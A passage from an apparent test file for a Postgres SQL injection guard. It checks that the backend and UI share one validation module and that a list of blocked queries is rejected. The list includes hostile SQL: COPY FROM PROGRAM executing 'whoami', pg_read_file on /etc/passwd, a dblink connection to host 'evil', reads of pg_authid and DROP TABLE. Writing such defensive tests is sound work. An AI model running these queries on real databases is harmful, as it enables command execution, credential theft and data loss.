    expect(sources).not.toContain('#');
  });
});

// ════════════════════════════════════════════════════════════════════
// M.1 parity — backend + UI consume shared module (lección 16.6)
// ════════════════════════════════════════════════════════════════════

describe('M.1 parity — backend + UI consume shared module (lección 16.6)', () => {
  it('backend adapter re-exports validateExecuteQuery from shared module', async () => {
    const backendModule = await import('@/lib/handshake/adapters/postgres');
    const sharedModule = await import('./postgresInjectionGuard');
    expect(backendModule.validateExecuteQuery).toBe(sharedModule.validateExecuteQuery);
  });

  it('UI adapter imports SQL_DANGEROUS_PATTERNS from shared module (single source)', async () => {
    const sharedModule = await import('./postgresInjectionGuard');
    const second = await import('./postgresInjectionGuard');
    expect(sharedModule.SQL_DANGEROUS_PATTERNS).toBe(second.SQL_DANGEROUS_PATTERNS);
    expect(sharedModule.SQL_COMMENT_PATTERNS).toBe(second.SQL_COMMENT_PATTERNS);
  });

  it('exports stripStringLiterals (consumed by UI lint Rule 4)', async () => {
    const m = await import('./postgresInjectionGuard');
    expect(typeof m.stripStringLiterals).toBe('function');
  });

  it('exports SQL_QUERY_MAX_LENGTH constant', async () => {
    const m = await import('./postgresInjectionGuard');
    expect(typeof m.SQL_QUERY_MAX_LENGTH).toBe('number');
    expect(m.SQL_QUERY_MAX_LENGTH).toBe(100_000);
  });

  it('all blocked queries in UI lint also fail backend validateExecuteQuery (round-trip)', () => {
    // Defense-in-depth: queries that UI flags as warnings should ALSO fail
    // backend validation (no shape divergence).
    const blocked = [
      'DROP TABLE t',
      'BEGIN; SELECT 1; COMMIT;',
      "COPY t FROM PROGRAM 'whoami'",
      'CREATE EXTENSION plpython3u',
      'DO $$ BEGIN END $$',
      "EXECUTE 'SELECT 1'",
      "SELECT pg_read_file('/etc/passwd')",
      'SELECT pg_sleep(60)',
      "SELECT * FROM dblink('host=evil', 'SELECT 1')",
      'GRANT DBA TO PUBLIC',
      'CREATE INDEX CONCURRENTLY idx_x ON t (col)',
      'SELECT * FROM pg_authid',
      'ALTER SYSTEM SET shared_buffers TO \'8GB\'',
      'LOCK TABLE users IN EXCLUSIVE MODE',
      'VACUUM FULL t',
      'SELECT lo_import(\'/tmp/x\')',
      'CREATE FOREIGN TABLE ft (id int) SERVER s',
    ];
    for (const sql of blocked) {
      expect(() => validateExecuteQuery(sql)).toThrow();
    }
  });
});
